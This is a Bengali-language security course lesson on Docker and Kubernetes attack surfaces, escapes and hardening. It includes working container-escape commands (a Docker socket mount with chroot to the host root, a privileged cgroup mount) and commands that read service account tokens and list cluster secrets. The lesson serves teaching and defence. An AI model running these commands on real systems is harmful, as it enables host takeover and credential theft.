# ক্লাস ৪২: কন্টেইনার সিকিউরিটি (Docker & Kubernetes) 🐳

## 📌 এই ক্লাসে যা শিখবেন

- Docker সিকিউরিটি ও Container Escape
- Kubernetes সিকিউরিটি
- Container Pentesting

---

## ১. Docker Security

### Docker Attack Surface

```
├── Privileged containers → Host full access
├── Docker socket mounted → Container থেকে host control
├── Sensitive volume mounts → /etc/, /root/ mount
├── Weak network isolation → Host network mode
├── Default capabilities → অপ্রয়োজনীয় capabilities
├── Outdated images → Known vulnerabilities
└── Secrets in image → ENV variables এ credentials
```

### Container Escape

```bash
# Privileged container check
cat /proc/1/cgroup | grep docker
hostname  # Random hash = container

# Docker socket mounted?
ls -la /var/run/docker.sock
# যদি থাকে → Host এ command চালানো সম্ভব!
docker -H unix:///var/run/docker.sock run -v /:/host -it alpine chroot /host

# Privileged container escape
mkdir /tmp/escape && mount -t cgroup -o rdma cgroup /tmp/escape
# বা nsenter দিয়ে host namespace access

# Deepce — Docker enumeration
./deepce.sh
```

### Docker Security Best Practices

```
├── Root ছাড়া user ব্যবহার (USER directive)
├── Read-only filesystem
├── Minimal base image (Alpine)
├── No privileged mode
├── Docker socket mount না করা
├── Secrets management (Docker Secrets)
├── Image scanning (Trivy, Snyk)
└── Network segmentation
```

---

## ২. Kubernetes Security

```
K8s Attack Surface:
├── Exposed API Server (6443)
├── Kubelet API (10250) → unauthenticated access
├── etcd (2379) → cluster data store
├── Dashboard → default credentials
├── RBAC misconfiguration
├── Service Account token abuse
└── Pod escape → Node compromise

# Enumeration
kubectl get pods --all-namespaces
kubectl get secrets --all-namespaces
kubectl auth can-i --list      # আমি কী কী করতে পারি?

# Service Account Token
cat /var/run/secrets/kubernetes.io/serviceaccount/token

# Tools:
├── kube-hunter → K8s vulnerability scanner
├── kubeaudit → K8s security audit
├── kubectl → Official CLI
└── Peirates → K8s pentesting tool
```

---

## ✅ চেকলিস্ট

- [ ] Docker security risks জানি
- [ ] Container escape techniques বুঝি
- [ ] Kubernetes basics ও attack surface জানি
- [ ] Container security best practices জানি

---

[⬅️ আগের ক্লাস](class-41.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ৪৩ — মোবাইল অ্যাপ সিকিউরিটি](class-43.md)
